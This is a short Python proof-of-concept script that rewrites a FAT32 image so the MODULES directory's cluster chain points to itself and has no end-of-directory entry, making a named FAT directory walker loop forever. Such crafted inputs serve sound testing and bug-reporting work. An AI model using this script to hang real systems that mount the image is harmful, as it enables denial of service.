#!/usr/bin/env python3
"""Make a FAT32 image whose MODULES directory's cluster chain loops back
on itself and holds no end-of-directory entry: fat_list / dir_find
(fs/fat.c dir_next) walk it for ever.

usage: craft_fat_cycle.py IN.img OUT.img
"""
import struct, sys

src, dst = sys.argv[1], sys.argv[2]
d = bytearray(open(src, 'rb').read())
bps, spc, rsvd, nfats = struct.unpack_from('<HBHB', d, 11)
fatsz = struct.unpack_from('<I', d, 36)[0]
root = struct.unpack_from('<I', d, 44)[0]
fat = rsvd * bps
data = (rsvd + nfats * fatsz) * bps
csize = spc * bps
def clus(c): return data + (c - 2) * csize
# find MODULES in the root directory
c = None
r = clus(root)
for i in range(0, csize, 32):
    e = d[r + i:r + i + 32]
    if e[:11] == b'MODULES    ':
        c = struct.unpack_from('<H', e, 26)[0] | (struct.unpack_from('<H', e, 20)[0] << 16)
assert c, 'no MODULES'
# every free entry of its cluster becomes a deleted one (0xE5): no end marker
base = clus(c)
for i in range(0, csize, 32):
    if d[base + i] == 0:
        d[base + i:base + i + 32] = b'\xe5' + b'X' * 10 + b'\x20' + b'\0' * 20
# its chain: the cluster points at itself, in every FAT
for f in range(nfats):
    struct.pack_into('<I', d, fat + f * fatsz * bps + 4 * c, c)
open(dst, 'wb').write(d)
print('MODULES cluster', c, 'now links to itself; written', dst)
